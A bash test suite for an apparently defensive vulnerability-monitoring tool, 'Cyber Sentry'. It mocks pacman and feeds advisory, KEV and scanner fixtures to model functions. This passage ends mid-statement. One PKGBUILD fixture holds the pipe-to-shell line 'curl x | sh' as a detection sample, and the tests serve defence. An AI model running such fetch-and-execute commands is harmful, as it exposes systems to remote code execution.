#!/bin/bash

# Unit tests for the Cyber Sentry fetch scripts and SentryModel.
#
# Runs the scripts against a mock environment: a fixture advisory cache, a fake
# `pacman` on PATH, and an isolated XDG_RUNTIME_DIR. Live endpoints are used
# for cve-fetch, epss-fetch, exploitdb-fetch, and alerts-fetch when reachable.

set -uo pipefail

cd "$(dirname "$0")/.."
ROOT=$(pwd)

pass=0
fail=0
fails=()

t() {
  local desc=$1
  shift
  if "$@" >/dev/null 2>&1; then
    pass=$((pass + 1))
    echo "  PASS  $desc"
  else
    fail=$((fail + 1))
    fails+=("$desc")
    echo "  FAIL  $desc"
  fi
}

old_path=$PATH
old_runtime=${XDG_RUNTIME_DIR:-}
old_fake=${FAKE_INSTALLED:-}

new_env() {
  mktemp -d "${TMPDIR:-/tmp}/sentry-test.XXXXXX"
}

mocked_pacman() {
  local env=$1
  mkdir -p "$env/bin"
  cat >"$env/bin/pacman" <<'EOF'
#!/bin/bash
# Mock pacman: prints the lines of FAKE_INSTALLED as "name version".
if [[ -n ${FAKE_INSTALLED:-} ]]; then
  while IFS= read -r line; do
    [[ -n $line ]] && printf '%s\n' "$line"
  done <<<"$FAKE_INSTALLED"
fi
exit 0
EOF
  chmod +x "$env/bin/pacman"
}

echo
echo "== arch-fetch correlation =="

env=$(new_env)
mocked_pacman "$env"
mkdir -p "$env/cache/omarchy-cyber-sentry"

cat >"$env/cache/omarchy-cyber-sentry/arch-advisories.json" <<'EOF'
[
  {"name":"AVG-VULN","packages":["mypkg"],"affected":"1.0-1","fixed":"2.0-1","severity":"High","type":"multiple issues","issues":["CVE-2026-0001"],"issue_date":"2026-01-01","status":"Fixed"},
  {"name":"AVG-CURRENT","packages":["mypkg"],"affected":"1.0-1","fixed":"1.0-1","severity":"Low","type":"integer overflow","issues":["CVE-2026-0002"],"issue_date":"2026-01-02","status":"Fixed"},
  {"name":"AVG-MISSING","packages":["not-installed"],"affected":"1.0-1","fixed":"2.0-1","severity":"Critical","type":"rce","issues":["CVE-2026-0003"],"issue_date":"2026-01-03","status":"Fixed"},
  {"name":"AVG-OPEN","packages":["mypkg"],"affected":"2.0-1","fixed":null,"severity":"Medium","type":"dos","issues":["CVE-2026-0004"],"issue_date":"2026-01-04","status":"Vulnerable"},
  {"name":"AVG-PAST","packages":["mypkg"],"affected":"0.5-1","fixed":null,"severity":"High","type":"info","issues":["CVE-2026-0009"],"issue_date":"2026-01-09","status":"Vulnerable"},
  {"name":"AVG-NOTAFECTED","packages":["mypkg"],"affected":"1.0-1","fixed":null,"severity":"High","type":"info","issues":["CVE-2026-0008"],"issue_date":"2026-01-08","status":"Not affected"},
  {"name":"AVG-EPOCH","packages":["epkg"],"affected":"1:9.9-1","fixed":"2:1.0-1","severity":"High","type":"bof","issues":["CVE-2026-0005"],"issue_date":"2026-01-05","status":"Fixed"},
  {"name":"AVG-PKGREL","packages":["pkg2"],"affected":"1.0-1","fixed":"1.0-2","severity":"High","type":"xss","issues":["CVE-2026-0006"],"issue_date":"2026-01-06","status":"Fixed"},
  {"name":"AVG-MULTI","packages":["a","b"],"affected":"1.0-1","fixed":"2.0-1","severity":"Critical","type":"rce","issues":["CVE-2026-0007"],"issue_date":"2026-01-07","status":"Fixed"}
]
EOF

export FAKE_INSTALLED=$'mypkg 1.0-1\nepkg 2:1.0-1\npkg2 1.0-2\na 1.5-1\nb 2.0-1'
export XDG_RUNTIME_DIR="$env/cache"
export PATH="$env/bin:$PATH"
# arch-fetch resolves pacman via a hardcoded absolute path (not ambient
# PATH) for security, so the PATH prepend above no longer reaches it — this
# explicit test-only seam (see _sentry-lib.sh) is what actually redirects
# it to the mock.
export SENTRY_TEST_PACMAN="$env/bin/pacman"

arch_out=$(./arch-fetch)
arch_json=$(jq -c . <<<"$arch_out")

t "advisory with installed < fixed is affected" \
  jq -e 'any(.advisories[]; .name == "AVG-VULN")' <<<"$arch_json"
t "advisory with installed == fixed is not affected" \
  jq -e 'all(.advisories[]; .name != "AVG-CURRENT")' <<<"$arch_json"
t "advisory for uninstalled package is not affected" \
  jq -e 'all(.advisories[]; .name != "AVG-MISSING")' <<<"$arch_json"
t "advisory with no fixed version but Vulnerable status flags package" \
  jq -e '.advisories[] | select(.name == "AVG-OPEN") | .unfixed == true' <<<"$arch_json"
t "open advisory with installed past the affected version is excluded" \
  jq -e 'all(.advisories[]; .name != "AVG-PAST")' <<<"$arch_json"
t "open advisory past the affected version is listed as unconfirmed" \
  jq -e '(.unconfirmed | length) == 1 and .unconfirmed[0].name == "AVG-PAST" and .unconfirmed[0].packages == "mypkg=1.0-1"' <<<"$arch_json"
t "advisory marked Not affected is excluded" \
  jq -e 'all(.advisories[]; .name != "AVG-NOTAFECTED")' <<<"$arch_json"
t "epoch-aware: newer epoch is not affected" \
  jq -e 'all(.advisories[]; .name != "AVG-EPOCH")' <<<"$arch_json"
t "pkgrel-aware: higher pkgrel is not affected" \
  jq -e 'all(.advisories[]; .name != "AVG-PKGREL")' <<<"$arch_json"
t "multi-package advisory lists only vulnerable package" \
  jq -e '.advisories[] | select(.name == "AVG-MULTI") | .packages == "a=1.5-1"' <<<"$arch_json"
t "advisory carries cves, severity, date, fixed" \
  jq -e '.advisories[] | select(.name == "AVG-VULN") | (.cves | length == 1) and (.severity == "High") and (.date == "2026-01-01") and (.fixed == "2.0-1")' <<<"$arch_json"
t "ok flag and installedChecked count present" \
  jq -e '.ok == true and .installedChecked == 5 and (.advisories | length) == 3' <<<"$arch_json"

echo
echo "== kev-fetch parsing =="

env2=$(new_env)
mkdir -p "$env2/cache/omarchy-cyber-sentry"
# The "recent" fixture entry's dateAdded must stay within --recent-days of
# whenever this suite runs, since kev-fetch computes its cutoff relative to
# the current wall-clock date, not a fixed point in time.
recent_date=$(date -u -d "2 days ago" +%Y-%m-%d 2>/dev/null || date -u -v-2d +%Y-%m-%d 2>/dev/null || "")
cat >"$env2/cache/omarchy-cyber-sentry/kev-catalog.json" <<EOF
{"catalogVersion":"2026.08.15","dateReleased":"2026-08-15T12:00:00Z","count":2,"vulnerabilities":[
  {"cveID":"CVE-2026-1001","vendorProject":"Acme","product":"Widget","vulnerabilityName":"Bad Widget","dateAdded":"$recent_date","shortDescription":"Exploited.","requiredAction":"Patch.","dueDate":"2026-09-05","knownRansomwareCampaignUse":"Known"},
  {"cveID":"CVE-2026-1002","vendorProject":"Globex","product":"Doohickey","vulnerabilityName":"Old Doohickey","dateAdded":"2026-01-01","shortDescription":"Old.","requiredAction":"Patch.","dueDate":"2026-01-22","knownRansomwareCampaignUse":"Unknown"}
]}
EOF
export XDG_RUNTIME_DIR="$env2/cache"

kev_out=$(./kev-fetch)
kev_json=$(jq -c . <<<"$kev_out")
t "kev-fetch parses the fixture and reports count" \
  jq -e '.ok == true and .count == 2' <<<"$kev_json"
t "kev-fetch emits the catalog fields" \
  jq -e '.vulnerabilities[0] | (.cveID == "CVE-2026-1001") and (.knownRansomwareCampaignUse == "Known") and (.shortDescription | length > 0)' <<<"$kev_json"

kev_recent=$(./kev-fetch --recent-days 7)
kev_recent_json=$(jq -c . <<<"$kev_recent")
t "kev-fetch --recent-days filters by dateAdded" \
  jq -e '.count == 1 and .vulnerabilities[0].cveID == "CVE-2026-1001"' <<<"$kev_recent_json"

echo
echo "== SentryModel.js functions =="

export PATH="$old_path"

model_test=$(node -e "
  const fs = require('fs');
  let src = fs.readFileSync(process.argv[1], 'utf8');
  src = src.replace(/^\\.pragma library\\s*\\n/m, '');
  const fns = [...src.matchAll(/function\\s+(\\w+)\\s*\\(/g)].map(m => m[1]);
  const exportLines = fns.map(f => 'exports.' + f + ' = ' + f + ';').join('\\n');
  const mod = {};
  new Function('exports', src + '\\n' + exportLines)(mod);

  // --- ransomware mapping ---
  const r1 = mod.kevRow({knownRansomwareCampaignUse:'Known',cveID:'CVE-2026-1001',vendorProject:'A',product:'B',vulnerabilityName:'X',dateAdded:'2026-01-01',shortDescription:'d',requiredAction:'a',dueDate:'2026-02-01'});
  const r2 = mod.kevRow({knownRansomwareCampaignUse:'Unknown',cveID:'CVE-2026-1002'});
  const r3 = mod.kevRow({cveID:'CVE-2026-1003'});

  // --- installed field ---
  const r4 = mod.kevRow({cveID:'CVE-X',vendorProject:'A',product:'B'});
  const r5 = mod.kevRow({cveID:'CVE-X'});

  // --- epss merge ---
  const archRow = mod.archRow({name:'AVG-1',severity:'High',packages:'foo',fixed:'2.0',cves:['CVE-2026-0001'],date:'2026-01-01'});
  const kevR = mod.kevRow({cveID:'CVE-2026-0002',vendorProject:'X',product:'Y',vulnerabilityName:'Z',dateAdded:'2026-08-01'});
  const rows = [archRow, kevR];
  const epssParsed = {ok:true,scores:{'CVE-2026-0001':{epss:'0.95',percentile:'0.99'},'CVE-2026-0002':{epss:'0.10',percentile:'0.50'}}};
  mod.epssMerge(rows, epssParsed);
  const epss1 = rows[0].epss;
  const epss2 = rows[1].epss;

  // --- exploit merge ---
  const eRows = [mod.archRow({name:'E1',severity:'High',packages:'bar',fixed:'3.0',cves:['CVE-2026-0010'],date:'2026-02-01'})];
  mod.exploitMerge(eRows, {ok:true,matches:{'CVE-2026-0010':['Title A','Title B']}});
  const exploit1 = eRows[0].exploitTitles.length;

  // --- installMerge ---
  const iRows = [mod.kevRow({cveID:'CVE-2026-0020',vendorProject:'Acme',product:'Widget',dateAdded:'2026-08-01'})];
  mod.installMerge(iRows, {'acme-widget':'1.0','something-else':'2.0'});
  const installed1 = iRows[0].installed;

  const iRows2 = [mod.kevRow({cveID:'CVE-2026-0021',vendorProject:'Tiny',product:'Z',dateAdded:'2026-08-01'})];
  mod.installMerge(iRows2, {'big-package':'1.0'});
  const installed2 = iRows2[0].installed;

  const kmRow = (v, p) => mod.kevRow({cveID:'CVE-1', vendorProject:v, product:p});
  const kmRows = [kmRow('Microsoft','Windows'), kmRow('Plex','Media Server'), kmRow('Sudo','Sudo'), kmRow('Linux','Kernel'), kmRow('Mozilla','Firefox and Thunderbird'), kmRow('FreeType','FreeType')];
  mod.installMerge(kmRows, {'kwindowsystem':'1','perplexity':'1','sudo':'1','linux':'1','firefox':'1','freetype2':'1'});
  const kevMatches = kmRows.map(r => r.installed).join(',');
  const ucRows = mod.buildRows({advisories:[],unconfirmed:[{name:'AVG-U',severity:'High',unconfirmed:true,unfixed:true}]});
  const ucSplit = mod.archRows(ucRows).length + '/' + mod.unconfirmedRows(ucRows).length + '/' + mod.fixableSummary(ucRows).total;
  const fmRows = mod.buildRows({advisories:[],unconfirmed:[{name:'A',unconfirmed:true,packages:'p=1',cves:['CVE-1','CVE-2'],lastAffected:'0.9'}]});
  const fmPart = mod.fixMerge(fmRows, {ok:true,fixed:{'CVE-1|p':{}}}).length;
  const fmAll = mod.fixMerge(fmRows, {ok:true,fixed:{'CVE-1|p':{},'CVE-2|p':{}}}).length;
  const fmKev = [kmRow('Sudo','Sudo')]; mod.installMerge(fmKev, {'sudo':'1'});
  const fmArgs = mod.fixArgs(fmRows.concat(fmKev)).join(' ');
  mod.fixMerge(fmKev, {ok:true,fixed:{'CVE-1|sudo':{}}});
  const fixMerged = fmPart + '/' + fmAll + '/' + fmKev[0].installed + '/' + fmArgs;
  let crashes = 0;
  for (const b of [null, 0, 'x', [], {}, {advisories:5}, {advisories:[null,1,'x',[]]}, {advisories:[],unconfirmed:[null]}, {vulnerabilities:[null]}, {cves:[null]}, {findings:[null]}, {findings:[{aliases:5}]}]) {
    for (let i = 0; i < 7; i++) {
      const a = Array(7).fill(null); a[i] = b;
      try { const r = mod.buildRows(...a); mod.installMerge(r, {sudo:'1'}); mod.fixArgs(r); mod.sortBySeverity(r); mod.affectedCount(b, 'Low'); r.forEach(x => { mod.riskScore(x); mod.notificationText(x); }); } catch (e) { crashes++; }
    }
  }
  const notifyOut = ['--exec', '-u', '--image=x', '-50% off', 'ok', '<b>-x', null].map(x => mod.notifyText(x, 500));
  const safeOut = mod.safeText('<img src=\"x\">A & B') + '|' + mod.safeText(null) + '|' + mod.safeText('abcdef', 3);
  const states = [{ok:false},{ok:true,stale:true},{ok:true,failed:1},{ok:true}].map(mod.sourceState).join(',');

  // --- kevRecentFilter ---
  var today = new Date().toISOString().slice(0,10);
  var oldDate = '2020-01-01';
  const allKev = [mod.kevRow({cveID:'CVE-NEW',dateAdded:today}), mod.kevRow({cveID:'CVE-OLD',dateAdded:oldDate})];
  const recent = mod.kevRecentFilter(allKev, 30);

  // --- markAllSeen ---
  const notif1 = {};
  const markRows = [{id:'X'},{id:'Y'}];
  mod.markAllSeen(markRows, notif1, 1000);
  const seen1 = notif1['X'] === 1000;
  const seen2 = notif1['Y'] === 1000;

  // --- newNotifiable ---
  const hour = 3600000;
  const nn = {'OLD':1000, 'GONE':1000};
  // Still present at last successful fetch (seen == prevSeenAt): no repeat.
  const nnStill = mod.newNotifiable([{id:'OLD'}], {'OLD':5*hour}, 5*hour, hour).length;
  // Never seen before: notifies.
  const nnNew = mod.newNotifiable([{id:'NEW'}], nn, 5*hour, hour).map(r => r.id).join(',');
  // Missing from fetches for >= cooldown, then back: notifies again.
  const nnBack = mod.newNotifiable([{id:'GONE'}], nn, 1000 + 2*hour, hour).length;
  // prevSeenAt unknown (shell reload): only unseen ids notify.
  const nnReload = mod.newNotifiable([{id:'OLD'},{id:'NEW'}], nn, 0, hour).map(r => r.id).join(',');

  // --- epssColor/epssLabel ---
  const ec1 = mod.epssColor('0.95');
  const ec2 = mod.epssColor('0');
  const el1 = mod.epssLabel('0.85');
  const el2 = mod.epssLabel('0');

  // --- nvdRow ---
  const nvd = mod.nvdRow({id:'CVE-2026-5000',severity:'Critical',score:9.8,description:'Bad',published:'2026-08-10'});
  const nvdType = nvd.type;
  const nvdScore = nvd.score;

  // --- ghsaRow ---
  const ghsaWithCve = mod.ghsaRow({id:'GHSA-aaaa-bbbb-cccc',cve_id:'CVE-2026-7000',severity:'high',summary:'Bad thing',published:'2026-08-11',score:8.1,package:'lodash',ecosystem:'npm',packageCount:1,references:['https://x']});
  const ghsaWithCveType = ghsaWithCve.type;
  const ghsaWithCveSeverity = ghsaWithCve.severity;
  const ghsaWithCveCve = mod.firstCve(ghsaWithCve);
  const ghsaWithCveDesc = ghsaWithCve.description;

  const ghsaNoCve = mod.ghsaRow({id:'GHSA-dddd-eeee-ffff',cve_id:'',severity:'critical',summary:'Other thing',published:'2026-08-12',package:'foo',ecosystem:'rust',packageCount:3,references:[]});
  const ghsaNoCveCve = mod.firstCve(ghsaNoCve);
  const ghsaNoCveDesc = ghsaNoCve.description;

  // --- mergeNvdAndGhsa ---
  const mergeNvd = [mod.nvdRow({id:'CVE-2026-8000',severity:'High',score:7.0,description:'D',published:'2026-08-01'})];
  const mergeGhsaDup = mod.ghsaRow({id:'GHSA-dup',cve_id:'CVE-2026-8000',severity:'high',summary:'dup',published:'2026-08-01',package:'p',ecosystem:'npm',packageCount:1,references:[]});
  const mergeGhsaNew = mod.ghsaRow({id:'GHSA-new',cve_id:'',severity:'high',summary:'new',published:'2026-08-02',package:'q',ecosystem:'npm',packageCount:1,references:[]});
  const merged = mod.mergeNvdAndGhsa(mergeNvd, [mergeGhsaDup, mergeGhsaNew]);
  const mergedIds = merged.map(function(r){return r.id}).sort().join(',');

  // --- trivyRow ---
  const trivyWithCve = mod.trivyRow({id:'CVE-2099-0099',image:'postgres:18',target:'postgres:18 (debian 12.5)',package:'openssl',installedVersion:'3.0.11-1',fixedVersion:'3.0.13-1',severity:'high',title:'openssl: test vuln',references:['https://x']});
  const trivyWithCveType = trivyWithCve.type;
  const trivyWithCveSeverity = trivyWithCve.severity;
  const trivyWithCveCve = mod.firstCve(trivyWithCve);
  const trivyWithCveUnfixed = trivyWithCve.unfixed;

  const trivyNoFix = mod.trivyRow({id:'GHSA-zzzz-yyyy-xxxx',image:'postgres:18',target:'t',package:'foo',installedVersion:'1.0',fixedVersion:'',severity:'critical',title:'no fix yet',references:[]});
  const trivyNoFixCve = mod.firstCve(trivyNoFix);
  const trivyNoFixUnfixed = trivyNoFix.unfixed;

  const trivyRowsFiltered = mod.trivyRows([trivyWithCve, mod.archRow({name:'X',severity:'High',packages:'p',fixed:'1.0',cves:['CVE-1'],date:'2026-01-01'})]);
  const trivyRowsFilteredCount = trivyRowsFiltered.length;

  // --- alertRow ---
  const alert = mod.alertRow({title:'NCSC-2026-0001 advisory',link:'https://example.com',date:'2026-08-15'});
  const alertType = alert.type;

  // --- archFixState ---
  const fixedRow = mod.archRow({name:'AVG-2',severity:'High',packages:'foo=1.0;bar=2.0',fixed:'3.0-1',cves:['CVE-2026-0030'],date:'2026-01-01'});
  const fixState = mod.archFixState(fixedRow);
  const unfixedRow = mod.archRow({name:'AVG-3',severity:'High',packages:'foo=1.0',fixed:'',unfixed:true,cves:['CVE-2026-0031'],date:'2026-01-01'});
  const noFixState = mod.archFixState(unfixedRow);
  const kevForFix = mod.kevRow({cveID:'CVE-2026-0032',vendorProject:'X',product:'Y',dateAdded:'2026-08-01'});
  const nonArchFixState = mod.archFixState(kevForFix);

  // --- fixableSummary ---
  const fixSumRows = [fixedRow, unfixedRow, kevForFix,
    mod.archRow({name:'AVG-4',severity:'Low',packages:'baz=1.0',fixed:'2.0-1',cves:['CVE-2026-0033'],date:'2026-01-01'})];
  const fixSum = mod.fixableSummary(fixSumRows);

  // --- parsePackageList ---
  const pkgList = mod.parsePackageList('foo 1.0-1\nbar-bin 2.3.4-1\n\nbaz 5.6.7-2\n');
  const pkgNames = pkgList.map(function(p){return p.name}).join(',');
  const pkgVersions = pkgList.map(function(p){return p.version}).join(',');
  const pkgCount = pkgList.length;
  const sortedNames = mod.sortByName([{name:'zeta'},{name:'alpha'},{name:'Middle'}]).map(function(p){return p.name}).join(',');

  // --- parseFlatpakList ---
  const flatpakList = mod.parseFlatpakList('org.mozilla.firefox\t130.0\ncom.spotify.Client\t1.2.3\n\norg.no.version\t\n');
  const flatpakNames = flatpakList.map(function(p){return p.name}).join(',');
  const flatpakVersions = flatpakList.map(function(p){return p.version}).join(',');
  const flatpakCount = flatpakList.length;

  // --- foreignPackages (AUR + Flatpak merge) ---
  const foreignMerged = mod.foreignPackages(
    [{name:'yay-bin', version:'12.3-1'}],
    [{name:'org.mozilla.firefox', version:'130.0'}]
  );
  const foreignSources = foreignMerged.map(function(p){return p.source}).sort().join(',');
  const foreignSorted = foreignMerged.map(function(p){return p.name}).join(',');
  const foreignEmptyBoth = mod.foreignPackages([], []).length;

  // --- watchlist ---
  const watchRow = mod.archRow({name:'AVG-99',severity:'Low',packages:'p',fixed:'1.0',cves:['CVE-2026-9999'],date:'2026-01-01'});
  const watchlist = ['CVE-2026-9999'];
  const isWatchedTrue = mod.isWatched(watchRow, watchlist);
  const isWatchedFalse = mod.isWatched(watchRow, []);
  const thresholdRows = [watchRow, mod.archRow({name:'AVG-98',severity:'Low',packages:'q',fixed:'1.0',cves:['CVE-2026-9998'],date:'2026-01-01'})];
  const filteredKeptIds = mod.filterByThresholdOrWatched(thresholdRows, 'High', watchlist).map(function(r){return r.id}).join(',');

  // --- dismiss ---
  const dismissRow = mod.archRow({name:'AVG-97',severity:'Critical',packages:'r',fixed:'1.0',cves:['CVE-2026-9997'],date:'2026-01-01'});
  const dismissedList = ['CVE-2026-9997'];
  const isDismissedTrue = mod.isDismissed(dismissRow, dismissedList);
  const isDismissedFalse = mod.isDismissed(dismissRow, []);
  const dismissKeptIds = mod.filterOutDismissed([dismissRow, watchRow], dismissedList).map(function(r){return r.id}).join(',');
  // Dismissal wins even over a row kept only because it's watchlisted:
  // watchRow is Low severity but survives a Critical threshold via the
  // watchlist override, then gets removed by dismissal on top of that.
  const dismissAfterWatchOverride = mod.filterOutDismissed(
    mod.filterByThresholdOrWatched([watchRow], 'Critical', watchlist),
    watchlist
  ).length === 0;

  // --- search ---
  const searchRow = mod.archRow({name:'AVG-96',severity:'High',packages:'openssl=3.0',fixed:'3.1',cves:['CVE-2026-9996'],date:'2026-01-01'});
  const searchMatchId = mod.matchesSearch(searchRow, 'AVG-96');
  const searchMatchPkg = mod.matchesSearch(searchRow, 'openssl');
  const searchMatchCase = mod.matchesSearch(searchRow, 'OPENSSL');
  const searchNoMatch = mod.matchesSearch(searchRow, 'nginx');
  const searchEmptyQueryMatches = mod.matchesSearch(searchRow, '');
  const searchAurPackage = mod.matchesSearch({name:'yay-bin', version:'12.3.5-1'}, 'yay');
  const searchFilteredIds = mod.filterBySearch([searchRow, watchRow], 'openssl').map(function(r){return r.id}).join(',');
  const searchFilteredEmptyQuery = mod.filterBySearch([searchRow, watchRow], '').length;

  // --- riskScore ---
  const riskPlain = mod.riskScore(mod.archRow({name:'AVG-90',severity:'Low',packages:'p',fixed:'1.0',cves:['CVE-2026-9990'],date:'2026-01-01'}));
  const riskKevOnly = mod.riskScore(mod.kevRow({cveID:'CVE-2026-9991',vendorProject:'X',product:'Y',dateAdded:'2026-01-01'}));
  const riskKevRansom = mod.riskScore(mod.kevRow({cveID:'CVE-2026-9992',vendorProject:'X',product:'Y',dateAdded:'2026-01-01',knownRansomwareCampaignUse:'Known'}));
  const riskExploitOnly = (function() {
    var r = mod.archRow({name:'AVG-91',severity:'High',packages:'q',fixed:'1.0',cves:['CVE-2026-9993'],date:'2026-01-01'});
    r.exploitTitles = ['Some PoC'];
    return mod.riskScore(r);
  })();
  const riskHighEpss = (function() {
    var r = mod.archRow({name:'AVG-92',severity:'High',packages:'r',fixed:'1.0',cves:['CVE-2026-9994'],date:'2026-01-01'});
    r.epss = '0.6';
    return mod.riskScore(r);
  })();
  const riskExploitPlusEpss = (function() {
    var r = mod.archRow({name:'AVG-93',severity:'High',packages:'s',fixed:'1.0',cves:['CVE-2026-9995'],date:'2026-01-01'});
    r.exploitTitles = ['Some PoC'];
    r.epss = '0.15';
    return mod.riskScore(r);
  })();
  const riskNullRow = mod.riskScore(null);

  // --- trend history ---
  var hist = [];
  hist = mod.appendHistoryPoint(hist, {t:'2026-01-01T00:00:00Z', badgeCount:1, kevCount:2}, 3);
  hist = mod.appendHistoryPoint(hist, {t:'2026-01-02T00:00:00Z', badgeCount:2, kevCount:3}, 3);
  hist = mod.appendHistoryPoint(hist, {t:'2026-01-03T00:00:00Z', badgeCount:3, kevCount:4}, 3);
  hist = mod.appendHistoryPoint(hist, {t:'2026-01-04T00:00:00Z', badgeCount:4, kevCount:5}, 3);
  const histLen = hist.length;
  const histFirstBadge = hist[0].badgeCount;

  const sparkFlat = mod.sparklinePoints([{badgeCount:5},{badgeCount:5}], 100, 20, 2);
  const sparkFlatYsMatch = sparkFlat.length === 2 && sparkFlat[0].y === sparkFlat[1].y;
  const sparkRange = mod.sparklinePoints([{badgeCount:0},{badgeCount:10}], 100, 20, 2);
  const sparkRangeMonotonic = sparkRange[1].x > sparkRange[0].x;
  const sparkEmptyLen = mod.sparklinePoints([], 100, 20, 2).length;

  // --- do-not-disturb ---
  const dndSameDayIn = mod.isWithinDnd('09:00', '17:00', new Date(2026,0,1,12,0));
  const dndSameDayOut = mod.isWithinDnd('09:00', '17:00', new Date(2026,0,1,20,0));
  const dndOvernightLateIn = mod.isWithinDnd('22:00', '07:00', new Date(2026,0,1,23,0));
  const dndOvernightEarlyIn = mod.isWithinDnd('22:00', '07:00', new Date(2026,0,1,3,0));
  const dndOvernightOut = mod.isWithinDnd('22:00', '07:00', new Date(2026,0,1,12,0));
  const dndBadInput = mod.isWithinDnd('bad', '07:00', new Date(2026,0,1,23,0));

  // --- osvRow ---
  const osv = mod.osvRow({id:'GHSA-xxxx',ecosystem:'npm',package:'lodash',version:'4.17.15',summary:'ReDoS',severity:'MEDIUM',references:['https://x'],aliases:['CVE-2020-28500']});
  const osvType = osv.type;
  const osvCve = mod.firstCve(osv);
  const osvNoAliasRow = mod.osvRow({id:'GHSA-yyyy',ecosystem:'PyPI',package:'foo',version:'1.0',summary:'S',severity:'HIGH',references:[],aliases:[]});
  const osvNoAliasCve = mod.firstCve(osvNoAliasRow);
  const osvMalRow = mod.osvRow({id:'MAL-2025-1',ecosystem:'npm',package:'evil',version:'1.0.0',severity:'CRITICAL'});
  const malList = mod.maliciousPackages({ok:true,findings:[
    {id:'MAL-2025-1',ecosystem:'npm',package:'evil',version:'1.0.0',malicious:true},
    {id:'GHSA-aaaa',ecosystem:'npm',package:'evil',version:'1.0.0',malicious:true},
    {id:'GHSA-bbbb',ecosystem:'npm',package:'lodash',version:'4.17.15',malicious:false}]});
  const malNone = mod.maliciousPackages({ok:false}).length;
  const ssvcActive = mod.ssvcText({exploitation:'active',automatable:'yes',technicalImpact:'total'});
  const ssvcNull = mod.ssvcText(null);
  const ssvcNone = mod.ssvcText({exploitation:'none',automatable:'no',technicalImpact:'partial'});
  const wRows = [
    mod.archRow({name:'AVG-W1',severity:'High',packages:'p',fixed:'1',cves:['CVE-2021-44228'],date:'2026-01-01'}),
    mod.archRow({name:'AVG-W2',severity:'High',packages:'p',fixed:'1',cves:['CVE-2026-0002'],date:'2026-01-01'}),
    mod.archRow({name:'AVG-W3',severity:'High',packages:'p',fixed:'1',cves:['CVE-2026-0003'],date:'2026-01-01'}),
    mod.archRow({name:'AVG-W4',severity:'High',packages:'p',fixed:'1',cves:['CVE-2026-0004'],date:'2026-01-01'}),
    mod.archRow({name:'AVG-W5',severity:'High',packages:'p',fixed:'1',cves:['CVE-2026-0005'],date:'2026-01-01'})];
  mod.weaponMerge(wRows, {ok:true, matches:{
    'CVE-2021-44228':{m:600,mn:'Log4Shell RCE',n:true},
    'CVE-2026-0002':{m:600,mn:'Great RCE'},
    'CVE-2026-0003':{m:300,mn:'Normal RCE'},
    'CVE-2026-0004':{n:true}}}, {ok:true, vulnerabilities:[{cveID:'CVE-2021-44228'}]});
  const ev = wRows.map(r => mod.exploitEvidence(r).label);
  const kevRowSkips = mod.exploitEvidence(Object.assign(mod.kevRow({cveID:'CVE-2021-44228'}), {inKev:true, msfRank:600, msfName:'x'})).label;
  const riskMsfOnly = mod.riskScore(wRows[1]).tier;
  const riskNucOnly = mod.riskScore(wRows[3]).tier;
  const riskInKev = mod.riskScore(wRows[0]).tier;
  const riskOverlap = mod.riskScore(Object.assign({}, wRows[2], {exploitTitles:['a'], nuclei:true})).points;
  const eolRowsT = mod.eolChecks({ok:true, items:[
    {name:'node',source:'mise',version:'25.9.0',product:'nodejs',cycle:'25',eol:true,eolFrom:'2026-06-01',soon:false},
    {name:'electron43',source:'pacman',version:'43.8.9',product:'electron',cycle:'43',eol:false,eolFrom:'2027-01-05',soon:true}]});
  const eolEmpty = mod.eolChecks({ok:false}).length;
  const progNote = mod.programNote({ok:true, unchecked:['~/go/bin/a','/opt/x/b'], skippedPrivate:2});
  const progNoteGone = mod.programNote({ok:true, unchecked:[], skippedPrivate:0, notInProgram:19});
  const progNoteEmpty = mod.programNote({ok:true, unchecked:[], skippedPrivate:0}) + mod.programNote({ok:false});
  const pkgKeyA = mod.pkgbuildChecks({ok:true, packages:1, withBuildScript:1, findings:[{package:'p',file:'PKGBUILD',kind:'pipe-to-shell',status:'warn',line:4,text:'x'}]})
    .filter(r => r.id.indexOf('pkgbuild:p:') === 0)[0];
  const pkgKeyB = mod.pkgbuildChecks({ok:true, packages:1, withBuildScript:1, findings:[{package:'p',file:'PKGBUILD',kind:'pipe-to-shell',status:'warn',line:9,text:'x'}]})
    .filter(r => r.id.indexOf('pkgbuild:p:') === 0)[0];
  const extKey = v => mod.extChecks({ok:true, listOk:true, listSize:3, editors:[], browsers:[],
    findings:[{kind:'sideloaded',where:'Brave',id:'abc',version:v,detail:'d'}]}).find(r => r.notifyKey).notifyKey;
  const eolGrouped = mod.eolChecks({ok:true, items:[
    {name:'node',source:'mise',version:'25.2.1',product:'nodejs',cycle:'25',eol:true,eolFrom:'2026-06-01',soon:false},
    {name:'node',source:'mise',version:'25.9.0',product:'nodejs',cycle:'25',eol:true,eolFrom:'2026-06-01',soon:false},
    {name:'electron',source:'pacman',version:'44',product:'electron',cycle:'44',eol:false,eolFrom:'2027-02-01',soon:true},
    {name:'electron44',source:'pacman',version:'44.11.2',product:'electron',cycle:'44',eol:false,eolFrom:'2027-02-01',soon:true},
    {name:'electron43',source:'pacman',version:'43.8.9',product:'electron',cycle:'43',eol:false,eolFrom:'2027-01-05',soon:true}]});
  const extRowsT = mod.extChecks({ok:true, listOk:true, listSize:280, editors:[{editor:'VS Code',count:3}], browsers:[{browser:'Brave',count:0}],
    findings:[{kind:'malicious',where:'VS Code',id:'evil.pub',version:'1.0',detail:'d'},{kind:'sideloaded',where:'Chromium',id:'abc',version:'',detail:'d'}]});
  const extClean = mod.extChecks({ok:true, listOk:true, listSize:280, editors:[{editor:'VS Code',count:3}], browsers:[], findings:[]});
  const extNoList = mod.extChecks({ok:true, listOk:false, listSize:0, editors:[{editor:'VS Code',count:3}], browsers:[], findings:[]});
  const pkgRows = mod.pkgbuildChecks({ok:true, packages:2, withBuildScript:1, findings:[{package:'evil',file:'PKGBUILD',kind:'pipe-to-shell',status:'warn',line:4,text:'  curl x | sh'}]});
  const pkgClean = mod.pkgbuildChecks({ok:true, packages:2, withBuildScript:1, findings:[]});
  const intNone = mod.integrityChecks({ok:true, available:false});
  const intChanged = mod.integrityChecks({ok:true, available:true, ageDays:2, stale:false, perms:1, other:0, missing:0,
    files:[{kind:'changed',package:'coreutils',path:'/usr/bin/ls',why:'Size mismatch'},{kind:'perms',package:'x',path:'/usr/bin/x',why:'GID mismatch'}]});
  const intClean = mod.integrityChecks({ok:true, available:true, ageDays:0, stale:false, perms:2, other:0, missing:0, files:[]});
  const intStale = mod.integrityChecks({ok:true, available:true, ageDays:20, stale:true, perms:0, other:0, missing:0, files:[]});
  const newRows = { intFailed: mod.integrityChecks({ok:false, error:'pacman could not finish the check'}),
